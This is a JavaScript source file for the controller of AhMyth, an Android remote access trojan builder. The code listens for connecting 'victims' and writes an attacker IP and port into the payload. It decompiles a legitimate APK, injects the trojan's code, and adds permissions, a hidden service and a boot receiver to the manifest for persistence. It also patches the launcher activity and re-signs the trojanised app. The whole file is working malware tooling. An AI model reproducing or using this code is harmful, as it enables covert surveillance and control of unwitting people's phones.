var app = angular.module('myapp', []);
const { remote } = require('electron');
var dialog = remote.dialog;
const { ipcRenderer } = require('electron');
var exec = require('child_process').exec;
var fs = require('fs-extra')
var victimsList = remote.require('./main');
const CONSTANTS = require(__dirname + '/assets/js/Constants')
var homeDir = require('homedir');
var path = require("path");
var xml2js = require('xml2js');

// Logger for renderer process
const { createLogger } = require('./assets/js/lib/logger');
const logger = createLogger('AppCtrl.js', 'AppCtrl');

//--------------------------------------------------------------
var viclist = {};
var dataPath = path.join(homeDir(), CONSTANTS.dataDir);
var downloadsPath = path.join(dataPath, CONSTANTS.downloadPath);
var outputPath = path.join(dataPath, CONSTANTS.outputApkPath);
//--------------------------------------------------------------


// App Controller for (index.html)
app.controller("AppCtrl", ($scope) => {
    $appCtrl = $scope;
    $appCtrl.victims = viclist;
    $appCtrl.isVictimSelected = true;
    $appCtrl.bindApk = { enable: false, method: 'BOOT' }; //default values for binding apk
    var log = document.getElementById("log");
    $appCtrl.logs = [];
    $('.menu .item')
        .tab();
    $('.ui.dropdown')
        .dropdown();

    const window = remote.getCurrentWindow();
    $appCtrl.close = () => {
        window.close();
    };

    $appCtrl.minimize = () => {
        window.minimize();
    };

    // when user clicks Listen button
    $appCtrl.Listen = (port) => {
        if (!port) {
            port = CONSTANTS.defaultPort;
        }

        // notify the main proccess about the port and let him start listening
        ipcRenderer.send("SocketIO:Listen", port);
        $appCtrl.Log("Listening on port => " + port, CONSTANTS.logStatus.SUCCESS);
        logger.info(`Listen button clicked, port: ${port}`);
    }


    // fired when main peoccess (main.js) send any new notification about new victim
    ipcRenderer.on('SocketIO:NewVictim', (event, index) => {
        // add the new victim to the list
        viclist[index] = victimsList.getVictim(index);
        $appCtrl.Log("New victim from " + viclist[index].ip);
        logger.info(`New victim connected: ${viclist[index].ip} (ID: ${index})`);
        $appCtrl.$apply();
    });


    // fired if listening brings error
    ipcRenderer.on("SocketIO:Listen", (event, error) => {
        $appCtrl.Log(error, CONSTANTS.logStatus.FAIL);
        logger.error(`Listen error: ${error}`);
        $appCtrl.isListen = false;
        $appCtrl.$apply()
    });


    // fired when main peoccess (main.js) send any new notification about disconnected victim
    ipcRenderer.on('SocketIO:RemoveVictim', (event, index) => {
        $appCtrl.Log("Victim disconnected " + viclist[index].ip);
        logger.info(`Victim disconnected: ${viclist[index].ip} (ID: ${index})`);
        // delete him from list
        delete viclist[index];
        $appCtrl.$apply();
    });


    // notify the main proccess (main.js) to open the lab
    $appCtrl.openLab = (index) => {
        ipcRenderer.send('openLabWindow', 'lab.html', index);
        logger.info(`Opening lab for victim ID: ${index}`);
    }


    // app logs to print any new log in the black terminal
    $appCtrl.Log = (msg, status) => {
        var fontColor = CONSTANTS.logColors.DEFAULT;
        if (status == CONSTANTS.logStatus.SUCCESS)
            fontColor = CONSTANTS.logColors.GREEN;
        else if (status == CONSTANTS.logStatus.FAIL)
            fontColor = CONSTANTS.logColors.RED;

        $appCtrl.logs.push({ date: new Date().toLocaleString(), msg: msg, color: fontColor });
        log.scrollTop = log.scrollHeight;
        if (!$appCtrl.$$phase)
            $appCtrl.$apply();
    }




    // function to open the dialog and choose apk to be bindded
    $appCtrl.BrowseApk = () => {
        dialog.showOpenDialog(function(fileNames) {
            // fileNames is an array that contains all the selected
            if (fileNames === undefined) {
                $appCtrl.Log("No file selected");
                logger.warn('No file selected in BrowseApk dialog');
            } else {
                $appCtrl.Log("File choosen  " + fileNames[0]);
                logger.info(`File selected for binding: ${fileNames[0]}`);
                readFile(fileNames[0]); // read the file
            }
        });

        function readFile(filepath) {
            $appCtrl.filePath = filepath;
            $appCtrl.$apply();
        }

    }




    // function to build the apk and sign it
    $appCtrl.GenerateApk = (apkFolder) => {

        $appCtrl.Log('Building ' + CONSTANTS.apkName + '...');
        logger.info(`APK build started for folder: ${apkFolder}`);
        var createApk = exec('java -jar "' + CONSTANTS.apktoolJar + '" b "' + apkFolder + '" -o "' + path.join(outputPath, CONSTANTS.apkName) + '"',
            (error, stdout, stderr) => {
                if (error !== null) {
                    $appCtrl.Log('Building Failed', CONSTANTS.logStatus.FAIL);
                    logger.error(`APK build failed: ${error.message}`, error.stack);
                    return;
                }

                $appCtrl.Log('Signing ' + CONSTANTS.apkName + '...');
                logger.info('Signing APK...');
                var signApk = exec('java -jar "' + CONSTANTS.signApkJar + '" "' + path.join(outputPath, CONSTANTS.apkName) + '"',
                    (error, stdout, stderr) => {
                        if (error !== null) {
                            $appCtrl.Log('Signing Failed', CONSTANTS.logStatus.FAIL);
                            logger.error(`APK signing failed: ${error.message}`, error.stack);
                            return;
                        }


                        fs.unlink(path.join(outputPath, CONSTANTS.apkName), (err) => {
                            if (err) throw err;

                            $appCtrl.Log('Apk built successfully', CONSTANTS.logStatus.SUCCESS);
                            $appCtrl.Log("The apk has been built on " + path.join(outputPath, CONSTANTS.signedApkName), CONSTANTS.logStatus.SUCCESS);
                            logger.info(`APK built successfully: ${path.join(outputPath, CONSTANTS.signedApkName)}`);

                        });
                    });
            });

    }




    // function to copy ahmyth source files to the orginal app
    // and if success go to generate the apk
    $appCtrl.CopyAhmythFilesAndGenerateApk = (apkFolder) => {

        $appCtrl.Log("Copying Ahmyth files to orginal app...");
        logger.info(`Copying AhMyth files to: ${apkFolder}`);
        fs.copy(path.join(CONSTANTS.ahmythApkFolderPath, "smali"), path.join(apkFolder, "smali"), (error) => {
            if (error) {
                $appCtrl.Log('Copying Failed', CONSTANTS.logStatus.FAIL);
                logger.error(`Copying AhMyth files failed: ${error.message}`, error.stack);
                return;
            }

            $appCtrl.GenerateApk(apkFolder);
        })

    };


    // function to modify the manifest with permissions and components
    // uses xml2js for robust XML parsing
    $appCtrl.modifyManifest = (manifest, bindingMethod) => {
        return new Promise((resolve, reject) => {
            var parser = new xml2js.Parser({ explicitArray: false });
            parser.parseString(manifest, (err, result) => {
                if (err) {
                    $appCtrl.Log('Manifest parsing failed: ' + err, CONSTANTS.logStatus.FAIL);
                    logger.error(`Manifest parsing failed: ${err}`, err);
                    reject(err);
                    return;
                }

                try {
                    // Ensure manifest structure
                    if (!result.manifest) {
                        throw new Error('Invalid manifest: missing root element');
                    }

                    var manifestObj = result.manifest;

                    // Build sets of existing permissions and features to avoid duplicates
                    var existingPerms = new Set();
                    var existingFeatures = new Set();

                    if (manifestObj['uses-permission']) {
                        var perms = Array.isArray(manifestObj['uses-permission']) ? manifestObj['uses-permission'] : [manifestObj['uses-permission']];
                        perms.forEach(p => {
                            if (p.$ && p.$['android:name']) {
                                existingPerms.add(p.$['android:name']);
                            }
                        });
                    }

                    if (manifestObj['uses-feature']) {
                        var features = Array.isArray(manifestObj['uses-feature']) ? manifestObj['uses-feature'] : [manifestObj['uses-feature']];
                        features.forEach(f => {
                            if (f.$ && f.$['android:name']) {
                                existingFeatures.add(f.$['android:name']);
                            }
                        });
                    }

                    // Inject missing permissions
                    CONSTANTS.permissions.forEach(permString => {
                        // Parse permission string to extract name
                        var match = permString.match(/android:name="([^"]+)"/);
                        if (match) {
                            var permName = match[1];
                            if (permString.startsWith('<uses-permission') && !existingPerms.has(permName)) {
                                if (!manifestObj['uses-permission']) manifestObj['uses-permission'] = [];
                                else if (!Array.isArray(manifestObj['uses-permission'])) manifestObj['uses-permission'] = [manifestObj['uses-permission']];
                                manifestObj['uses-permission'].push({ '$': { 'android:name': permName } });
                                existingPerms.add(permName);
                            } else if (permString.startsWith('<uses-feature') && !existingFeatures.has(permName)) {
                                if (!manifestObj['uses-feature']) manifestObj['uses-feature'] = [];
                                else if (!Array.isArray(manifestObj['uses-feature'])) manifestObj['uses-feature'] = [manifestObj['uses-feature']];
                                manifestObj['uses-feature'].push({ '$': { 'android:name': permName } });
                                existingFeatures.add(permName);
                            }
                        }
                    });

                    // Inject service and receiver based on binding method
                    if (!manifestObj.application) {
                        manifestObj.application = { '$': {} };
                    }
                    if (!manifestObj.application.service) manifestObj.application.service = [];
                    else if (!Array.isArray(manifestObj.application.service)) manifestObj.application.service = [manifestObj.application.service];

                    if (!manifestObj.application.receiver) manifestObj.application.receiver = [];
                    else if (!Array.isArray(manifestObj.application.receiver)) manifestObj.application.receiver = [manifestObj.application.receiver];

                    // Add MainService
                    var hasMainService = manifestObj.application.service.some(s => s.$ && s.$['android:name'] === 'ahmyth.mine.king.ahmyth.MainService');
                    if (!hasMainService) {
                        manifestObj.application.service.push({
                            '$': {
                                'android:name': 'ahmyth.mine.king.ahmyth.MainService',
                                'android:enabled': 'true',
                                'android:exported': 'false'
                            }
                        });
                    }

                    if (bindingMethod === 'BOOT') {
                        // Add MyReceiver for BOOT_COMPLETED
                        var hasMyReceiver = manifestObj.application.receiver.some(r => r.$ && r.$['android:name'] === 'ahmyth.mine.king.ahmyth.MyReceiver');
                        if (!hasMyReceiver) {
                            manifestObj.application.receiver.push({
                                '$': {
                                    'android:name': 'ahmyth.mine.king.ahmyth.MyReceiver',
                                    'android:enabled': 'true',
                                    'android:exported': 'true'
                                },
                                'intent-filter': {
                                    'action': { '$': { 'android:name': 'android.intent.action.BOOT_COMPLETED' } }
                                }
                            });
                        }
                    }

                    // Rebuild XML
                    var builder = new xml2js.Builder({ headless: true, renderOpts: { pretty: true, indent: '    ', newline: '\n' } });
                    var xml = builder.buildObject({ manifest: manifestObj });
                    resolve(xml);
                } catch (e) {
                    $appCtrl.Log('Manifest modification failed: ' + e, CONSTANTS.logStatus.FAIL);
                    logger.error(`Manifest modification failed: ${e}`, e);
                    reject(e);
                }
            });
        });
    };




    // function to use onBoot method
    // it will bind ahmyth to orginal app
    // and ahmyth will start once the device rebooted
    // if success then go to copy all the rest ahmyth files to orginal app
    // this method is working almost on every app
    $appCtrl.BindOnBoot = (apkFolder) => {
        fs.readFile(path.join(apkFolder, "AndroidManifest.xml"), 'utf8', (error, data) => {
            if (error) {
                $appCtrl.Log('Reading AndroidManifest.xml Failed', CONSTANTS.logStatus.FAIL);
                logger.error(`Reading AndroidManifest.xml failed: ${error.message}`, error.stack);
                return;
            }

            $appCtrl.Log('Modifying AndroidManifest.xml...');
            logger.info('Modifying AndroidManifest.xml for BOOT binding');
            $appCtrl.modifyManifest(data, 'BOOT')
                .then(newManifest => {
                    fs.writeFile(path.join(apkFolder, "AndroidManifest.xml"), newManifest, 'utf8', (error) => {
                        if (error) {
                            $appCtrl.Log('Writing AndroidManifest.xml Failed', CONSTANTS.logStatus.FAIL);
                            logger.error(`Writing AndroidManifest.xml failed: ${error.message}`, error.stack);
                            return;
                        }
                        $appCtrl.CopyAhmythFilesAndGenerateApk(apkFolder);
                    });
                })
                .catch(err => {
                    $appCtrl.Log('Manifest modification failed: ' + err, CONSTANTS.logStatus.FAIL);
                    logger.error(`Manifest modification failed: ${err}`, err);
                });
        });
    };





    // function to use OnLauncher method
    // it will bind ahmyth to orginal app
    // and ahmyth will start once the orginal app started
    // if success then go to copy all the rest ahmyth files to orginal app
    // this method is not working on every app (unstable)
    $appCtrl.BindOnLauncher = (apkFolder) => {

        $appCtrl.Log('Finding launcher activity from AndroidManifest.xml...');
        logger.info('Finding launcher activity for ACTIVITY binding');
        fs.readFile(path.join(apkFolder, "AndroidManifest.xml"), 'utf8', (error, data) => {
            if (error) {
                $appCtrl.Log('Reading AndroidManifest.xml Failed', CONSTANTS.logStatus.FAIL);
                logger.error(`Reading AndroidManifest.xml failed: ${error.message}`, error.stack);
                return;
            }

            GetLauncherActivity(data, path.join(apkFolder, "smali/"))
                .then(launcherPath => {
                    if (launcherPath == -1) {
                        $appCtrl.Log("Cannot find the launcher activity , try the other binding method.", CONSTANTS.logStatus.FAIL);
                        logger.warn('Cannot find launcher activity');
                        return;
                    }

                    $appCtrl.Log('Modifying AndroidManifest.xml...');
                    logger.info(`Launcher activity found: ${launcherPath}`);
                    return $appCtrl.modifyManifest(data, 'ACTIVITY')
                        .then(newManifest => {
                            return { manifest: newManifest, launcherPath: launcherPath };
                        });
                })
                .then(result => {
                    fs.writeFile(path.join(apkFolder, "AndroidManifest.xml"), result.manifest, 'utf8', (error) => {
                        if (error) {
                            $appCtrl.Log('Writing AndroidManifest.xml Failed', CONSTANTS.logStatus.FAIL);
                            logger.error(`Writing AndroidManifest.xml failed: ${error.message}`, error.stack);
                            return;
                        }

                        $appCtrl.Log("Fetching launcher activity...");
                        logger.info('Fetching launcher activity smali file');
                        fs.readFile(result.launcherPath, 'utf8', (error, data) => {
                            if (error) {
                                $appCtrl.Log('Reading launcher activity Failed ', CONSTANTS.logStatus.FAIL);
                                logger.error(`Reading launcher activity failed: ${error.message}`, error.stack);
                                return;
                            }

                            // Convert smali class path to internal name for Intent
                            var className = result.launcherPath.substring(result.launcherPath.indexOf("smali/") + 6, result.launcherPath.indexOf(".smali")).replace(/\//g, '/');
                            var startService = CONSTANTS.serviceSrc + className + CONSTANTS.serviceStart;

                            var key = CONSTANTS.orgAppKey;
                            $appCtrl.Log("Modifiying launcher activity...");
                            logger.info(`Modifying launcher activity: ${className}`);
                            var output = data.substring(0, data.indexOf(key) + key.length) + startService + data.substring(data.indexOf(key) + key.length);
                            fs.writeFile(result.launcherPath, output, 'utf8', (error) => {
                                if (error) {
                                    $appCtrl.Log('Modifying launcher activity Failed', CONSTANTS.logStatus.FAIL);
                                    logger.error(`Modifying launcher activity failed: ${error.message}`, error.stack);
                                    return;
                                }

                                $appCtrl.CopyAhmythFilesAndGenerateApk(apkFolder);

                            });
                        });
                    });
                })
                .catch(err => {
                    $appCtrl.Log('BindOnLauncher failed: ' + err, CONSTANTS.logStatus.FAIL);
                    logger.error(`BindOnLauncher failed: ${err}`, err);
                });
        });
    }

    // fired when user click build buttom
    // collect the ip and port and start building
    $appCtrl.Build = (ip, port) => {
        if (!ip) {
            $appCtrl.Log('IP Address Cannot Be Empty.', CONSTANTS.logStatus.FAIL);
            logger.warn('Build attempted with empty IP');
            return;
        } else if (!port) {
            port = CONSTANTS.defaultPort;
        } else if (port > 65535 || port <= 1024) {
            $appCtrl.Log('Choose ports from range (1024,65535)', CONSTANTS.logStatus.FAIL);
            logger.warn(`Invalid port: ${port}`);
            return;
        }


        // open ahmyth source file and modifiy the ip and port to the users' ones
        var ipPortFile = path.join(CONSTANTS.ahmythApkFolderPath, CONSTANTS.IOSocketPath);
        $appCtrl.Log('Reading (ip:port) file from ' + CONSTANTS.apkName + '...');
        logger.info(`Reading IP/Port file: ${ipPortFile}`);
        fs.readFile(ipPortFile, 'utf8', (error, data) => {
            if (error) {
                $appCtrl.Log('Reading (ip:port) file Failed', CONSTANTS.logStatus.FAIL);
                logger.error(`Reading IP/Port file failed: ${error.message}`, error.stack);
                return;
            }

            $appCtrl.Log('Adding source ip:port to ' + CONSTANTS.apkName + '...');
            $appCtrl.Log('Adding source ip:port to ' + ipPortFile + '...');
            logger.info(`Setting IP:Port to ${ip}:${port}`);
            var result = data.replace(data.substring(data.indexOf("http://"), data.indexOf("?model=")), "http://" + ip + ":" + port);
            fs.writeFile(ipPortFile, result, 'utf8', (error) => {
                if (error) {
                    $appCtrl.Log('Adding source ip:port Failed', CONSTANTS.logStatus.FAIL);
                    logger.error(`Writing IP/Port file failed: ${error.message}`, error.stack);
                    return;
                }

                // check if bind apk is enabled
                if (!$appCtrl.bindApk.enable) {
                    $appCtrl.GenerateApk(CONSTANTS.ahmythApkFolderPath);

                } else {
                    // generate a solid ahmyth apk
                    var filePath = $appCtrl.filePath;
                    if (filePath == null) {
                        $appCtrl.Log("Browse the apk which you want to bind", CONSTANTS.logStatus.FAIL);
                        logger.warn('Bind APK enabled but no file selected');
                        return;
                    } else if (!filePath.includes(".apk")) {
                        $appCtrl.Log("It is not an apk file", CONSTANTS.logStatus.FAIL);
                        logger.warn(`Selected file is not an APK: ${filePath}`);
                        return;
                    }


                    var apkFolder = filePath.substring(0, filePath.indexOf(".apk"));
                    $appCtrl.Log('Decompiling ' + filePath + "...");
                    logger.info(`Decompiling APK: ${filePath}`);
                    var decompileApk = exec('java -jar "' + CONSTANTS.apktoolJar + '" d "' + filePath + '" -f -o "' + apkFolder + '"',
                        (error, stdout, stderr) => {
                            if (error !== null) {
                                $appCtrl.Log('Decompilation Failed', CONSTANTS.logStatus.FAIL);
                                logger.error(`APK decompilation failed: ${error.message}`, error.stack);
                                return;
                            }

                            if ($appCtrl.bindApk.method == 'BOOT')
                                $appCtrl.BindOnBoot(apkFolder);

                            else if ($appCtrl.bindApk.method == 'ACTIVITY')
                                $appCtrl.BindOnLauncher(apkFolder);

                        });
                }
            });
        });
    }




});





//function to extract the launcher activity from the orginal app
//Rewritten using xml2js for robust manifest parsing (fixes Issue #315)
function GetLauncherActivity(manifest, smaliPath) {
    return new Promise((resolve, reject) => {
        var parser = new xml2js.Parser({ explicitArray: false });
        parser.parseString(manifest, (err, result) => {
            if (err) {
                logger.error(`GetLauncherActivity XML parsing error: ${err}`, err);
                reject(err);
                return;
            }

            try {
                if (!result.manifest || !result.manifest.application) {
                    resolve(-1);
                    return;
                }

                var app = result.manifest.application;
                var launcherActivityName = null;

                // 1. Check for activity-alias with LAUNCHER category (highest priority)
                if (app['activity-alias']) {
                    var aliases = Array.isArray(app['activity-alias']) ? app['activity-alias'] : [app['activity-alias']];
                    for (var alias of aliases) {
                        if (alias['intent-filter']) {
                            var filters = Array.isArray(alias['intent-filter']) ? alias['intent-filter'] : [alias['intent-filter']];
                            for (var filter of filters) {
                                var actions = filter.action ? (Array.isArray(filter.action) ? filter.action : [filter.action]) : [];
                                var categories = filter.category ? (Array.isArray(filter.category) ? filter.category : [filter.category]) : [];
                                var hasMain = actions.some(a => a.$ && a.$['android:name'] === 'android.intent.action.MAIN');
                                var hasLauncher = categories.some(c => c.$ && c.$['android:name'] === 'android.intent.category.LAUNCHER');
                                if (hasMain && hasLauncher && alias.$ && alias.$['android:targetActivity']) {
                                    launcherActivityName = alias.$['android:targetActivity'];
                                    break;
                                }
                            }
                        }
                        if (launcherActivityName) break;
                    }
                }

                // 2. Fallback: Check for activity with LAUNCHER category
                if (!launcherActivityName && app.activity) {
                    var activities = Array.isArray(app.activity) ? app.activity : [app.activity];
                    for (var activity of activities) {
                        if (activity['intent-filter']) {
                            var filters = Array.isArray(activity['intent-filter']) ? activity['intent-filter'] : [activity['intent-filter']];
                            for (var filter of filters) {
                                var actions = filter.action ? (Array.isArray(filter.action) ? filter.action : [filter.action]) : [];
                                var categories = filter.category ? (Array.isArray(filter.category) ? filter.category : [filter.category]) : [];
                                var hasMain = actions.some(a => a.$ && a.$['android:name'] === 'android.intent.action.MAIN');
                                var hasLauncher = categories.some(c => c.$ && c.$['android:name'] === 'android.intent.category.LAUNCHER');
                                if (hasMain && hasLauncher && activity.$ && activity.$['android:name']) {
                                    launcherActivityName = activity.$['android:name'];
                                    break;
                                }
                            }
                        }
                        if (launcherActivityName) break;
                    }
                }

                // 3. Fallback: Check for application class name (if no launcher activity found)
                if (!launcherActivityName && app.$ && app.$['android:name']) {
                    launcherActivityName = app.$['android:name'];
                }

                if (!launcherActivityName) {
                    logger.warn('No launcher activity found in manifest');
                    resolve(-1);
                    return;
                }

                // Convert class name to smali file path
                var smaliFileName = launcherActivityName.replace(/\./g, '/') + '.smali';
                var fullPath = path.join(smaliPath, smaliFileName);

                // Check if file exists
                fs.pathExists(fullPath, (err, exists) => {
                    if (exists) {
                        logger.info(`Launcher activity smali found: ${fullPath}`);
                        resolve(fullPath);
                    } else {
                        logger.warn(`Launcher activity smali not found at ${fullPath}, searching recursively`);
                        // Try to find it recursively
                        findSmaliFile(smaliPath, smaliFileName)
                            .then(found => resolve(found))
                            .catch(() => resolve(-1));
                    }
                });

            } catch (e) {
                logger.error(`GetLauncherActivity error: ${e}`, e);
                reject(e);
            }
        });
    });
}

function findSmaliFile(dir, fileName) {
    return new Promise((resolve, reject) => {
        fs.walk(dir)
            .on('data', (item) => {
                if (item.path.endsWith(fileName)) {
                    resolve(item.path);
                }
            })
            .on('end', () => reject(new Error('File not found')))
            .on('error', reject);
    });
}